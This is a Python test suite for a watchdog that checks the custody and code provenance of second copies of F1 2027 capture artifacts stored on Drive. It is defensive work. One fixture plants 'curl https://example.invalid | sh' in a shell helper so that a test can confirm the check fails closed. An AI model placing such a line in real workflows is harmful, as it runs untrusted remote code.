        for name in ("f1-2027-capture-2027_bahrain_race-a-11", "f1-2027-capture-2027_bahrain_race-z-11-1",
                     "f1-2027-capture-2027_bahrain_race-a-x-1", "f1-2027-capture-2027_saudi_arabia_race-a-11-1"):
            r = self.assess([(name, self.zip_a)])
            self.assertEqual((r["status"], r["rejected"]), ("FAIL_MISSED_CAPTURE_WINDOW", []), name)

    def test_valid_replica_beyond_first_100_runs_found(self):
        runs = [run_entry(1000 + i) for i in range(150)] + [run_entry()]
        r = self.assess([(self.name_a, self.zip_a)], runs=runs)
        self.assertEqual(r["status"], "OK_COMPLETE_SINGLE_REPLICA")
        self.assertFalse(r["catalog_truncated"])

    def test_catalog_beyond_page_cap_is_reported_not_missed(self):
        runs = [run_entry(1000 + i) for i in range(wd.MAX_PAGES * 100)]
        r = self.assess([], runs=runs)
        self.assertEqual(r["status"], "FAIL_CATALOG_TRUNCATED")

    def test_feed_gap_reported_not_hidden(self):
        r = self.assess([(self.name_a, self.zip_a)])
        v = r["verified"][0]
        self.assertIn("max_growth_gap_s", v)
        self.assertTrue(v["feed_gap_over_5_min"])   # fake recorder stops after 3 lines

    def test_token_never_forwarded_cross_host(self):
        import urllib.request
        handler = wd.StripCrossHostToken()
        req = urllib.request.Request("https://api.github.com/x", headers={"Authorization": "Bearer t"})
        new = handler.redirect_request(req, None, 302, "", {}, "https://blob.example.net/y")
        self.assertIsNone(new.get_header("Authorization"))
        with self.assertRaises(ValueError):
            handler.redirect_request(req, None, 302, "", {}, "http://blob.example.net/y")


import base64 as _b64  # noqa: E402
import f1_2027_drive_relay_v1 as relay  # noqa: E402


def _fake_relay():
    store, ids = {}, {}

    def post(url, payload):
        data = _b64.b64decode(payload["data_b64"])
        key = (payload["folder"], payload["name"])
        reused = key in store
        store[key] = data
        ids.setdefault(key, f"FILEID_{len(ids):06d}")
        return {"ok": True, "file_id": ids[key], "folder_id": "FOLDER_abcdef123",
                "name": payload["name"], "folder": payload["folder"], "bytes": len(data),
                "sha256": hashlib.sha256(data).hexdigest(), "reused": reused}
    return post


def real_drive_report(capture_zip, *, art_id=0, name="f1-2027-capture-2027_bahrain_race-a-11-1",
                      run_id="11", attempt="1", replica="a", drill=False, producer_run=500):
    """A report produced by the actual uploader (fake transport) from the capture artifact."""
    with tempfile.TemporaryDirectory() as tmp:
        d = Path(tmp) / "orig"
        with zipfile.ZipFile(io.BytesIO(capture_zip)) as z:
            z.extractall(d)
        rep = relay.copy(d, session_id="2027_bahrain_race", replica=replica, run_id=run_id,
                          attempt=attempt, drill=drill, url="u", secret="s" * 64,
                          post=_fake_relay(), sleep=lambda s: None,
                          first_copy={"status": "FOUND", "artifact_id": art_id,
                                      "artifact_name": name, "artifact_digest": digest(capture_zip)})
    rep["producer"] = producer_of(producer_run)
    return rep


def producer_of(copy_run_id, attempt=1, sha="abc1230000000000000000000000000000000000", branch="main"):
    return {"run_id": str(copy_run_id), "run_attempt": str(attempt), "sha": sha,
            "workflow_ref": f"{wd.REPO}/.github/workflows/f1-2027-live-capture-drive-copy.yml@refs/heads/{branch}"}


def report_zip(report):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("report.json", json.dumps(report))
    return buf.getvalue()


COPY_PATH = ".github/workflows/f1-2027-live-capture-drive-copy.yml"


def copy_run(run_id, capture_run=11, replica="a", attempt=1, status="completed", **over):
    run = {"id": run_id, "status": status, "path": COPY_PATH, "run_attempt": 1,
           "event": "workflow_dispatch", "triggering_actor": {"login": "github-actions[bot]"},
           "repository": {"full_name": wd.REPO}, "head_sha": "abc1230000000000000000000000000000000000", "head_branch": "main",
           "created_at": "2027-03-14T18:31:00Z",
           "display_title": f"F1 2027 drive copy 2027_bahrain_race {replica} {capture_run}-{attempt}"}
    run.update(over)
    return run


def git_blob(data):
    return hashlib.sha1(b"blob %d\0" % len(data) + data).hexdigest()


class FakeRepo:
    """contents/ and compare/ endpoints over in-memory commit trees (path -> bytes)."""

    ROOT = Path(__file__).resolve().parents[1]

    @classmethod
    def tree(cls):
        out = {".github/workflows/f1-2027-live-capture-drive-copy.yml":
               (cls.ROOT / ".github/workflows/f1-2027-live-capture-drive-copy.yml").read_bytes()}
        for f in sorted((cls.ROOT / "scripts/live_capture").glob("*.py")):
            out[f"scripts/live_capture/{f.name}"] = f.read_bytes()
        return out

    def __init__(self, trees, ahead=(), behind=(), diverged=(), symlinks=()):
        self.trees, self.ahead, self.behind, self.diverged = trees, set(ahead), set(behind), set(diverged)
        self.symlinks = set(symlinks)

    def __call__(self, path, **kw):
        if path.startswith("compare/"):
            a, b = path[len("compare/"):].split("...")
            if (a, b) in self.ahead:
                return json.dumps({"status": "ahead", "behind_by": 0, "merge_base_commit": {"sha": a}}).encode()
            if (a, b) in self.behind:
                return json.dumps({"status": "behind", "behind_by": 1, "merge_base_commit": {"sha": b}}).encode()
            if (a, b) in self.diverged:
                return json.dumps({"status": "diverged", "behind_by": 1, "merge_base_commit": {"sha": "c" * 40}}).encode()
            raise urllib.error.HTTPError(path, 404, "nf", {}, None)
        fpath, ref = path[len("contents/"):].split("?ref=")
        tree = self.trees.get(ref)
        if tree is None:
            raise urllib.error.HTTPError(path, 404, "nf", {}, None)
        if fpath in tree:
            if fpath.rsplit("/", 1)[1] in self.symlinks:
                return json.dumps({"type": "symlink", "sha": git_blob(tree[fpath])}).encode()
            return json.dumps({"type": "file", "sha": git_blob(tree[fpath]), "encoding": "base64",
                               "content": _b64.b64encode(tree[fpath]).decode()}).encode()
        prefix = fpath.rstrip("/") + "/"
        items = [{"name": p[len(prefix):], "path": p, "sha": git_blob(d),
                  "type": "symlink" if p[len(prefix):] in self.symlinks else "file"}
                 for p, d in tree.items() if p.startswith(prefix) and "/" not in p[len(prefix):]]
        if not items:
            raise urllib.error.HTTPError(path, 404, "nf", {}, None)
        return json.dumps(items + [{"name": "gdrive_relay", "type": "dir", "sha": "d" * 40}]).encode()


class SecondCopyCustodyTests(unittest.TestCase):
    """Codex D1/D1-R1/D1-R2: second-copy custody is separate, strict and never blocks the first copy."""

    capture = WatchdogTests.capture
    setUp = WatchdogTests.setUp
    fetcher = WatchdogTests.fetcher

    def assess(self, artifacts, copy_runs=(), copy_arts=None, runs=None, at="2027-03-14T19:00:00Z",
               phase="first", code=None):
        """copy_arts: {copy_run_id: [(name, zip_bytes[, digest])]}; code: FakeRepo for contents/compare"""
        base = self.fetcher(artifacts, runs=runs)
        blobs, listing = [], {}
        for rid, items in (copy_arts or {}).items():
            listing[rid] = []
            for item in items:
                blobs.append(item[1])
                listing[rid].append({"id": 1000 + len(blobs) - 1, "name": item[0], "expired": False,
                                     "digest": item[2] if len(item) > 2 else digest(item[1])})

        def fetch(path, **kw):
            if code is not None and (path.startswith("compare/") or (
                    path.startswith("contents/") and "f1_2027_session_calendar.json" not in path)):
                return code(path)
            if path.startswith("actions/workflows/f1-2027-live-capture-drive-copy.yml/runs"):
                page = int(path.rsplit("page=", 1)[1]) if "page=" in path else 1
                return json.dumps({"workflow_runs": list(copy_runs) if page == 1 else []}).encode()
            if path.startswith("actions/runs/") and int(path.split("/")[2]) in listing:
                page = int(path.rsplit("page=", 1)[1]) if "page=" in path else 1
                return json.dumps({"artifacts": listing[int(path.split("/")[2])] if page == 1 else []}).encode()
            if path.startswith("actions/artifacts/") and int(path.split("/")[2]) >= 1000:
                return blobs[int(path.split("/")[2]) - 1000]
            return base(path, **kw)
        return wd.assess(self.record, T(at), fetch=fetch, phase=phase)

    DRIVE = "f1-2027-drive-copy-2027_bahrain_race-a-11-1"

    def verified_setup(self, report=None):
        report = report if report is not None else real_drive_report(self.zip_a)
        return dict(copy_runs=[copy_run(500)], copy_arts={500: [(self.DRIVE, report_zip(report))]})

    def test_positive_fixture_comes_from_the_real_uploader(self):
        rep = real_drive_report(self.zip_a)
        self.assertEqual(rep["status"], "DRIVE_COPY_VERIFIED")
        self.assertEqual(relay.validate_success_report(rep, session_id="2027_bahrain_race", replica="a",
                                                       run_id="11", attempt="1", drill=False), (True, "OK"))

    def test_verified_second_copy(self):
        r = self.assess([(self.name_a, self.zip_a)], **self.verified_setup())
        self.assertEqual(r["status"], "OK_COMPLETE_SINGLE_REPLICA")
        self.assertEqual(r["custody_status"], "SECOND_COPY_VERIFIED")
        self.assertTrue(r["verified"][0]["second_copy_manifest_file_id"].startswith("FILEID_"))

    def test_missing_copy_run_fails_custody_not_coverage(self):
        r = self.assess([(self.name_a, self.zip_a)])
        self.assertEqual(r["status"], "OK_COMPLETE_SINGLE_REPLICA")      # first copy unchanged
        self.assertEqual(r["custody_status"], "FAIL_SECOND_COPY_NOT_VERIFIED")
        self.assertEqual(r["verified"][0]["second_copy"], "MISSING")
        self.assertEqual(wd.alert_title(r, "2027_bahrain_race"), "[F1-2027-CAPTURE-CUSTODY] 2027_bahrain_race")
        body = wd.alert_body(r, session_id="2027_bahrain_race", drill=False, watchdog_run_url="u",
                             runs_base_url="r", report_artifact="a", mention="@F1Lllewellyn")
        self.assertIn("no TRUSTED, verified Drive second copy", body)

    def test_copy_still_running_is_pending_not_missed_and_not_green(self):
        """D1-R1: the first-copy check at +30 is not blocked or falsified by a running copy."""
        r = self.assess([(self.name_a, self.zip_a)], copy_runs=[copy_run(500, status="in_progress")])
        self.assertEqual(r["status"], "OK_COMPLETE_SINGLE_REPLICA")
        self.assertEqual(r["custody_status"], "PENDING_SECOND_COPY_IN_PROGRESS")
        self.assertEqual(r["verified"][0]["second_copy"], "PENDING")
        with tempfile.TemporaryDirectory() as tmp:
            rep = Path(tmp) / "r.json"
            with mock.patch.object(wd, "assess", return_value=r), mock.patch("sys.stdout", io.StringIO()):
                code = wd.main(["watchdog", "--session-id", "2027_bahrain_race", "--report", str(rep)])
        self.assertEqual(code, 0)       # no false alert while the copy is legitimately running

    def test_one_verified_one_pending_and_both_pending(self):
        b = dict(self.manifest, replica="b", github_run_id="13")
        zip_b = make_zip(b, self.raw, self.cps)
        arts = [(self.name_a, self.zip_a), ("f1-2027-capture-2027_bahrain_race-b-13-1", zip_b)]
        setup = self.verified_setup()
        setup["copy_runs"] = setup["copy_runs"] + [copy_run(501, capture_run=13, replica="b", status="queued")]
        r = self.assess(arts, runs=[run_entry(), run_entry(13)], **setup)
        self.assertEqual(r["status"], "OK_COMPLETE_WINDOW_RETAINED")
        self.assertEqual(r["custody_status"], "PENDING_SECOND_COPY_IN_PROGRESS")
        r = self.assess(arts, runs=[run_entry(), run_entry(13)],
                        copy_runs=[copy_run(500, status="in_progress"),
                                   copy_run(501, capture_run=13, replica="b", status="in_progress")])
        self.assertEqual(r["custody_status"], "PENDING_SECOND_COPY_IN_PROGRESS")

    def test_one_verified_one_missing_fails(self):
        b = dict(self.manifest, replica="b", github_run_id="13")
        arts = [(self.name_a, self.zip_a),
                ("f1-2027-capture-2027_bahrain_race-b-13-1", make_zip(b, self.raw, self.cps))]
        r = self.assess(arts, runs=[run_entry(), run_entry(13)], **self.verified_setup())
        self.assertEqual(r["custody_status"], "FAIL_SECOND_COPY_NOT_VERIFIED")

    def test_terminal_failures_never_verify(self):
        good = real_drive_report(self.zip_a)
        cases = {
            "FAILED": dict(good, status="FAIL_DRIVE_COPY"),
            "FAILED ": dict(good, status="FAIL_DRIVE_COPY_DEADLINE"),
            "UNVERIFIED_REPORT_IDENTITY": dict(good, run_attempt="2"),
            "UNVERIFIED_REPORT_SCHEMA": dict(good, schema="other"),
            "UNVERIFIED_NOT_BOUND_TO_FIRST_COPY": dict(good, first_copy=dict(good["first_copy"], artifact_id=7)),
            "UNVERIFIED_FILES_DIFFER_FROM_FIRST_COPY": real_drive_report(make_zip(self.manifest, self.raw + b"x", self.cps)),
        }
        cases["UNVERIFIED_FILES_DIFFER_FROM_FIRST_COPY"]["first_copy"] = good["first_copy"]
        for want, rep in cases.items():
            r = self.assess([(self.name_a, self.zip_a)], **self.verified_setup(rep))
            self.assertEqual(r["verified"][0]["second_copy"], want.strip(), want)
            self.assertEqual(r["custody_status"], "FAIL_SECOND_COPY_NOT_VERIFIED", want)
        # completed copy run with no report, cancelled copy run, bad report digest
        r = self.assess([(self.name_a, self.zip_a)], copy_runs=[copy_run(500)], copy_arts={500: []})
        self.assertEqual(r["verified"][0]["second_copy"], "MISSING_REPORT")
        r = self.assess([(self.name_a, self.zip_a)], copy_runs=[copy_run(500)],
                        copy_arts={500: [(self.DRIVE, report_zip(good), "sha256:" + "0" * 64)]})
        self.assertEqual(r["verified"][0]["second_copy"], "UNVERIFIED_REPORT_DIGEST")

    def test_codex_d1r2_incomplete_receipts_are_rejected(self):
        """D1-R2: blank ids, missing part data, garbage hash, wrong drill flag, duplicates."""
        good = real_drive_report(self.zip_a)
        part0 = good["parts"][0]
        bad_reports = {
            "FOLDER_ID": dict(good, drive_folder_id=""),
            "MANIFEST_RECEIPT": dict(good, manifest=dict(good["manifest"], drive_file_id="")),
            "PART_RECEIPT": dict(good, parts=[{"index": 0}]),
            "BUNDLE_HASH_OR_SIZE": dict(good, bundle_sha256="garbage"),
            "DRILL_FLAG": dict(good, drill=True),
            "DUPLICATE_DRIVE_IDS": dict(good, manifest=dict(good["manifest"], drive_file_id=part0["drive_file_id"])),
            "PART_SIZES_DO_NOT_SUM_TO_BUNDLE": dict(good, bundle_bytes=good["bundle_bytes"] + 1),
            "FILE_LIST": dict(good, files_in_bundle=good["files_in_bundle"] + good["files_in_bundle"][:1]),
        }
        bad_reports["PART_RECEIPT "] = dict(good, parts=[dict(part0, readback_sha256="0" * 64)])
        bad_reports["PART_RECEIPT  "] = dict(good, parts=[dict(part0, drive_folder_id="FOLDER_other00")])
        for why, rep in bad_reports.items():
            ok, got = relay.validate_success_report(rep, session_id="2027_bahrain_race", replica="a",
                                                    run_id="11", attempt="1", drill=False)
            self.assertFalse(ok, why)
            self.assertEqual(got, why.strip(), why)
            r = self.assess([(self.name_a, self.zip_a)], **self.verified_setup(rep))
            self.assertEqual(r["verified"][0]["second_copy"], "UNVERIFIED_RECEIPT", why)
            self.assertEqual(r["custody_status"], "FAIL_SECOND_COPY_NOT_VERIFIED", why)

    def test_custody_status_rules(self):
        self.assertEqual(wd.custody_status([], False), "NOT_APPLICABLE_NO_VERIFIED_ORIGINALS")
        hold = [{"second_copy": "HOLD_DRILL_NOT_CONFIGURED"}]
        self.assertEqual(wd.custody_status(hold, True), "HOLD_DRILL_SECOND_COPY_NOT_CONFIGURED")
        self.assertEqual(wd.custody_status(hold, False), "FAIL_SECOND_COPY_NOT_VERIFIED")
        self.assertEqual(wd.custody_status([{"second_copy": "PENDING"}, {"second_copy": "MISSING"}], False),
                         "FAIL_SECOND_COPY_NOT_VERIFIED")

    def test_custody_failure_makes_watchdog_exit_nonzero(self):
        with tempfile.TemporaryDirectory() as tmp:
            rep = Path(tmp) / "r.json"
            with mock.patch.object(wd, "assess", return_value={
                    "status": "OK_COMPLETE_SINGLE_REPLICA",
                    "custody_status": "FAIL_SECOND_COPY_NOT_VERIFIED"}), \
                    mock.patch("sys.stdout", io.StringIO()):
                code = wd.main(["watchdog", "--session-id", "2027_bahrain_race", "--report", str(rep)])
        self.assertEqual(code, 2)

    def test_fetch_first_copy_binds_exact_artifact(self):
        fetch = self.fetcher([(self.name_a, self.zip_a)])
        with tempfile.TemporaryDirectory() as tmp:
            out = Path(tmp) / "a.zip"
            meta = wd.fetch_first_copy(fetch, "2027_bahrain_race", "a", "11", "1", out)
            self.assertEqual(meta["status"], "FOUND")
            self.assertEqual(out.read_bytes(), self.zip_a)
            self.assertEqual(meta["artifact_digest"], digest(self.zip_a))
            bad = self.fetcher([(self.name_a, self.zip_a, "sha256:" + "0" * 64)])
            self.assertEqual(wd.fetch_first_copy(bad, "2027_bahrain_race", "a", "11", "1", out)["status"],
                             "DIGEST_MISMATCH")
            self.assertEqual(wd.fetch_first_copy(fetch, "2027_bahrain_race", "b", "11", "1", out)["status"],
                             "NOT_FOUND")

    def test_workflows_split_copy_from_capture(self):
        cap_wf = (WORKFLOWS / "f1-2027-live-capture.yml").read_text()
        copy_wf = (WORKFLOWS / "f1-2027-live-capture-drive-copy.yml").read_text()
        self.assertNotIn("GDRIVE", cap_wf.replace("Drive", ""))
        self.assertIn("f1-2027-live-capture-drive-copy.yml/dispatches", cap_wf)
        self.assertLess(cap_wf.index("Retain original bytes"), cap_wf.index("Start the Drive second copy"))
        self.assertIn("run-name: F1 2027 drive copy ${{ inputs.session_id }} ${{ inputs.replica }} "
                      "${{ inputs.capture_run_id }}-${{ inputs.capture_attempt }}", copy_wf)
        self.assertIn("if: ${{ always() && needs.copy.result != 'success' }}", copy_wf)
        self.assertIn("[F1-2027-CAPTURE-CUSTODY]", copy_wf)
        self.assertIn("ALERT_MENTION: '@F1Lllewellyn'", copy_wf)
        self.assertIn("--budget-seconds 2700", copy_wf)
        # Watchdog schedule unchanged: +30 minutes after the window.
        self.assertEqual(cal.WATCHDOG_DELAY_MIN, 30)   # alert schedule unchanged

    # ---- Matt 2026-12-17 16:35Z "Add the later check" / Codex 16:25Z D1-R3 ----

    def run_main(self, result, phase="first"):
        with tempfile.TemporaryDirectory() as tmp:
            rep, summ = Path(tmp) / "r.json", Path(tmp) / "summary.md"
            with mock.patch.object(wd, "assess", return_value=result) as m, \
                    mock.patch.dict(os.environ, {"GITHUB_STEP_SUMMARY": str(summ)}), \
                    mock.patch("sys.stdout", io.StringIO()):
                code = wd.main(["watchdog", "--session-id", "2027_bahrain_race", "--phase", phase,
                                "--report", str(rep)])
            return code, summ.read_text(), m.call_args.kwargs.get("phase")

    def test_terminal_check_fails_a_copy_still_queued_or_running(self):
        """D1-R3: queued forever / stuck copy is green at +30 but a tagged failure at +120."""
        for status in ("queued", "in_progress", "waiting"):
            first = self.assess([(self.name_a, self.zip_a)], copy_runs=[copy_run(500, status=status)])
            self.assertEqual(first["custody_status"], "PENDING_SECOND_COPY_IN_PROGRESS")
            self.assertEqual(first["verified"][0]["second_copy_pending_minutes"], 29)
            for at in ("2027-03-14T20:30:00Z", "2027-03-15T00:00:00Z"):
                r = self.assess([(self.name_a, self.zip_a)], copy_runs=[copy_run(500, status=status)],
                                at=at, phase="terminal")
                self.assertEqual(r["status"], "OK_COMPLETE_SINGLE_REPLICA", status)   # first copy kept
                self.assertEqual(r["custody_status"], "FAIL_SECOND_COPY_NOT_FINISHED_BY_DEADLINE", status)
                self.assertEqual(r["phase"], "terminal")
                self.assertEqual(r["custody_deadline_utc"], "2027-03-14T20:30:00Z")
                self.assertEqual(wd.alert_title(r, "2027_bahrain_race"),
                                 "[F1-2027-CAPTURE-CUSTODY] 2027_bahrain_race")
                body = wd.alert_body(r, session_id="2027_bahrain_race", drill=False, watchdog_run_url="u",
                                     runs_base_url="r", report_artifact="a", mention="@F1Lllewellyn")
                self.assertTrue(body.startswith("@F1Lllewellyn"))
                self.assertIn("had still not finished 120 minutes after the window", body)
                self.assertEqual(self.run_main(r, "terminal")[0], 2)

    def test_terminal_check_independent_of_copy_runs_own_alert(self):
        """Missing copy run, copy cancelled before its alert, report missing on apparent success,
        copy failed: all fail at +120 whatever happened to the copy run's alert job."""
        arts = [(self.name_a, self.zip_a)]
        cases = [
            ("MISSING", dict()),
            ("MISSING_REPORT", dict(copy_runs=[copy_run(500, conclusion="cancelled")], copy_arts={500: []})),
            ("MISSING_REPORT", dict(copy_runs=[copy_run(500, conclusion="success")], copy_arts={500: []})),
            ("FAILED", self.verified_setup(dict(real_drive_report(self.zip_a), status="FAIL_DRIVE_COPY"))),
        ]
        for want, kw in cases:
            r = self.assess(arts, at="2027-03-14T20:30:00Z", phase="terminal", **kw)
            self.assertEqual(r["verified"][0]["second_copy"], want)
            self.assertEqual(r["custody_status"], "FAIL_SECOND_COPY_NOT_VERIFIED")

    def test_terminal_check_passes_a_finished_verified_copy(self):
        r = self.assess([(self.name_a, self.zip_a)], at="2027-03-14T20:30:00Z", phase="terminal",
                        **self.verified_setup())
        self.assertEqual(r["custody_status"], "SECOND_COPY_VERIFIED")
        code, summary, phase = self.run_main(r, "terminal")
        self.assertEqual((code, phase), (0, "terminal"))
        self.assertIn("second copy (Drive) `SECOND_COPY_VERIFIED`", summary)

    def test_terminal_check_with_two_replicas_one_still_pending(self):
        b = dict(self.manifest, replica="b", github_run_id="13")
        arts = [(self.name_a, self.zip_a),
                ("f1-2027-capture-2027_bahrain_race-b-13-1", make_zip(b, self.raw, self.cps))]
        setup = self.verified_setup()
        setup["copy_runs"] = setup["copy_runs"] + [copy_run(501, capture_run=13, replica="b", status="queued")]
        r = self.assess(arts, runs=[run_entry(), run_entry(13)], at="2027-03-14T20:30:00Z",
                        phase="terminal", **setup)
        self.assertEqual(r["status"], "OK_COMPLETE_WINDOW_RETAINED")
        self.assertEqual(r["custody_status"], "FAIL_SECOND_COPY_NOT_FINISHED_BY_DEADLINE")

    def test_summary_reports_custody_and_pending_age_not_just_first_copy(self):
        r = self.assess([(self.name_a, self.zip_a)], copy_runs=[copy_run(500, status="queued")])
        code, summary, _ = self.run_main(r)
        self.assertEqual(code, 0)
        self.assertIn("second copy (Drive) `PENDING_SECOND_COPY_IN_PROGRESS`", summary)
        self.assertIn("pending 29 min, since 2027-03-14T18:31:00Z", summary)
        self.assertIn("terminal deadline `2027-03-14T20:30:00Z`", summary)

    def test_bad_phase_rejected(self):
        with self.assertRaises(ValueError):
            wd.assess(self.record, T("2027-03-14T19:00:00Z"), fetch=lambda p, **k: b"{}", phase="later")

    def test_copy_from_unreviewed_code_never_verifies(self):
        """D1-R2 follow-up: Codex's counterexample (foreign head, branch, attempt 7) and kin."""
        good = real_drive_report(self.zip_a)
        foreign = [
            ("COPY_LINEAGE_UNVERIFIABLE", dict(head_sha="unreviewed-foreign-head")),
            ("HEAD_BRANCH", dict(head_branch="unreviewed-branch")),
            ("TRIGGERING_ACTOR", dict(triggering_actor={"login": "F1Lllewellyn"})),
            ("EVENT", dict(event="push")),
            ("REPOSITORY", dict(repository={"full_name": "someone/else"})),
        ]
        for why, over in foreign:
            r = self.assess([(self.name_a, self.zip_a)], copy_runs=[copy_run(500, **over)],
                            copy_arts={500: [(self.DRIVE, report_zip(good))]}, code=FakeRepo({}))
            self.assertEqual(r["verified"][0]["second_copy"], "UNVERIFIED_COPY_RUN_PROVENANCE", why)
            self.assertEqual(r["verified"][0]["second_copy_provenance_problem"], why)
            self.assertEqual(r["custody_status"], "FAIL_SECOND_COPY_NOT_VERIFIED", why)
        # a foreign run that is still queued cannot make custody look PENDING either
        r = self.assess([(self.name_a, self.zip_a)],
                        copy_runs=[copy_run(500, status="queued", head_sha="unreviewed-foreign-head")],
                        code=FakeRepo({}))
        self.assertEqual(r["custody_status"], "FAIL_SECOND_COPY_NOT_VERIFIED")
        # report produced by a different run, attempt, commit or workflow file
        producers = [producer_of(501), producer_of(500, attempt=7), producer_of(500, sha="other"),
                     producer_of(500, branch="unreviewed-branch"), None]
        for prod in producers:
            rep = dict(good, producer=prod)
            r = self.assess([(self.name_a, self.zip_a)], **self.verified_setup(rep))
            self.assertEqual(r["verified"][0]["second_copy"], "UNVERIFIED_REPORT_PRODUCER", prod)
        r = self.assess([(self.name_a, self.zip_a)], copy_runs=[copy_run(500, run_attempt=7)],
                        copy_arts={500: [(self.DRIVE, report_zip(good))]})
        self.assertEqual(r["verified"][0]["second_copy"], "UNVERIFIED_REPORT_PRODUCER")

    CAP, LATER = "abc1230000000000000000000000000000000000", "b" * 40

    def later_copy(self, repo, **over):
        good = real_drive_report(self.zip_a)
        good["producer"] = producer_of(500, sha=self.LATER)
        return self.assess([(self.name_a, self.zip_a)],
                           copy_runs=[copy_run(500, head_sha=self.LATER, **over)],
                           copy_arts={500: [(self.DRIVE, report_zip(good))]}, code=repo,
                           runs=[run_entry(head_sha=self.CAP)])

    def problem(self, r):
        v = r["verified"][0]
        return v["second_copy"], v.get("second_copy_provenance_problem")

    def test_executed_code_is_derived_from_the_workflow_and_imports(self):
        """P410-R1: the set comes from the workflow's scripts and their import closure, not a list."""
        repo = FakeRepo({self.CAP: FakeRepo.tree()})
        got = set(wd.executed_code(repo, self.CAP))
        self.assertEqual(got, {
            ".github/workflows/f1-2027-live-capture-drive-copy.yml",
            "scripts/live_capture/f1_2027_capture_watchdog_v1.py",
            "scripts/live_capture/f1_2027_drive_relay_v1.py",
            "scripts/live_capture/f1_2027_calendar_v1.py",
            "scripts/live_capture/f1_2027_live_capture_v1.py",   # Codex R1: imported by the watchdog
        })

    def test_later_descendant_with_identical_executed_code_verifies(self):
        """Drill 2026-12-18: a dashboard-only commit moved main between capture and copy."""
        later = FakeRepo.tree()
        later["latest/readiness_dashboards/combined_readiness_dashboard.json"] = b"{}"
        repo = FakeRepo({self.CAP: FakeRepo.tree(), self.LATER: later}, ahead={(self.CAP, self.LATER)})
        r = self.later_copy(repo)
        self.assertEqual(r["verified"][0]["second_copy"], "VERIFIED")
        self.assertEqual(r["custody_status"], "SECOND_COPY_VERIFIED")

    def test_any_change_to_an_executed_file_fails_including_the_imported_capture_module(self):
        for path in sorted(wd.executed_code(FakeRepo({self.CAP: FakeRepo.tree()}), self.CAP)):
            later = FakeRepo.tree()
            later[path] = later[path] + b"\n# changed\n"
            repo = FakeRepo({self.CAP: FakeRepo.tree(), self.LATER: later}, ahead={(self.CAP, self.LATER)})
            # An edited copy workflow is first of all an unreviewed one.
            want = "COPY_CODE_UNVERIFIABLE" if path == self.WF else "COPY_CODE_DIFFERS"
            self.assertEqual(self.problem(self.later_copy(repo)),
                             ("UNVERIFIED_COPY_RUN_PROVENANCE", want), path)

    def test_a_newly_imported_module_is_followed(self):
        later = FakeRepo.tree()
        later["scripts/live_capture/f1_2027_extra_v1.py"] = b"X = 1\n"
        relay_path = "scripts/live_capture/f1_2027_drive_relay_v1.py"
        later[relay_path] = later[relay_path].replace(b"import json", b"import json\nimport f1_2027_extra_v1", 1)
        repo = FakeRepo({self.CAP: FakeRepo.tree(), self.LATER: later})
        self.assertIn("scripts/live_capture/f1_2027_extra_v1.py", wd.executed_code(repo, self.LATER))

    def test_copy_commit_must_descend_from_the_capture_commit(self):
        """P410-R2: an older ancestor, a diverged commit or unknown lineage never qualifies."""
        trees = {self.CAP: FakeRepo.tree(), self.LATER: FakeRepo.tree()}
        cases = [
            ("COPY_COMMIT_NOT_DESCENDANT", FakeRepo(trees, behind={(self.CAP, self.LATER)})),     # copy older
            ("COPY_COMMIT_NOT_DESCENDANT", FakeRepo(trees, diverged={(self.CAP, self.LATER)})),
            ("COPY_LINEAGE_UNVERIFIABLE", FakeRepo(trees)),                                   # compare fails
        ]
        for want, repo in cases:
            self.assertEqual(self.problem(self.later_copy(repo)), ("UNVERIFIED_COPY_RUN_PROVENANCE", want))
        self.assertEqual(self.problem(self.later_copy(FakeRepo(trees, ahead={(self.CAP, self.LATER)})))[0],
                         "VERIFIED")
        r = self.later_copy(FakeRepo(trees, ahead={(self.CAP, self.LATER)}), head_branch="other")
        self.assertEqual(self.problem(r)[1], "HEAD_BRANCH")

    def test_unreadable_or_ambiguous_code_fails_closed(self):
        variants = {}
        t = FakeRepo.tree(); del t["scripts/live_capture/f1_2027_live_capture_v1.py"]
        variants["missing imported module"] = t
        t = FakeRepo.tree(); t["scripts/live_capture/f1_2027_drive_relay_v1.py"] += b"\nimport importlib\n"
        variants["dynamic import marker"] = t
        variants["symlinked module"] = FakeRepo.tree()
        for name, later in variants.items():
            repo = FakeRepo({self.CAP: FakeRepo.tree(), self.LATER: later}, ahead={(self.CAP, self.LATER)},
                            symlinks={"f1_2027_calendar_v1.py"} if name == "symlinked module" else ())
            want = "COPY_CODE_DIFFERS" if name == "missing imported module" else "COPY_CODE_UNVERIFIABLE"
            self.assertEqual(self.problem(self.later_copy(repo)),
                             ("UNVERIFIED_COPY_RUN_PROVENANCE", want), name)

    WF = ".github/workflows/f1-2027-live-capture-drive-copy.yml"
    RELAY_LINE = b"          python scripts/live_capture/f1_2027_drive_relay_v1.py \\\n"

    def with_workflow(self, tree, before=b"", replace=None):
        """tree with the copy workflow changed: `before` inserted ahead of the relay call, or (old, new)."""
        wf = tree[self.WF]
        if replace:
            assert replace[0] in wf, replace[0]
            wf = wf.replace(replace[0], replace[1], 1)
        if before:
            assert self.RELAY_LINE in wf
            wf = wf.replace(self.RELAY_LINE, before + self.RELAY_LINE, 1)
        tree[self.WF] = wf
        return tree

    def test_codex_r1_fixture_sourced_shell_helper_beside_valid_python_fails_closed(self):
        """Codex R1 residual 2026-12-18: same workflow (valid python call PLUS a sourced shell
        helper) at both commits, and the ONLY changed blob is the helper. It must not verify."""
        helper = "scripts/live_capture/f1_2027_copy_env.sh"
        cap = self.with_workflow(FakeRepo.tree(), before=b"          source " + helper.encode() + b"\n")
        cap[helper] = b"export X=1\n"
        later = dict(cap)
        later[helper] = b"export X=1\ncurl https://example.invalid | sh\n"
        changed = {p for p in cap if cap[p] != later[p]}
        self.assertEqual(changed, {helper})
        repo = FakeRepo({self.CAP: cap, self.LATER: later}, ahead={(self.CAP, self.LATER)})
        self.assertEqual(self.problem(self.later_copy(repo)),
                         ("UNVERIFIED_COPY_RUN_PROVENANCE", "COPY_CODE_UNVERIFIABLE"))
        with self.assertRaises(wd.CodeIdentityError):
            wd.executed_code(repo, self.CAP)

    def test_unrecognised_executable_forms_fail_closed_even_beside_valid_python(self):
        helper_forms = {
            "dot-source": b"          . scripts/live_capture/env.sh\n",
            "bash script": b"          bash scripts/live_capture/env.sh\n",
            "sh script": b"          sh scripts/live_capture/env.sh\n",
            "direct exec": b"          ./scripts/live_capture/env.sh\n",
            "chained source": b"          set -e; source scripts/live_capture/env.sh\n",
            "and-chained": b"          true && bash scripts/live_capture/env.sh\n",
            "if-guarded": b"          if true; then source scripts/live_capture/env.sh; fi\n",
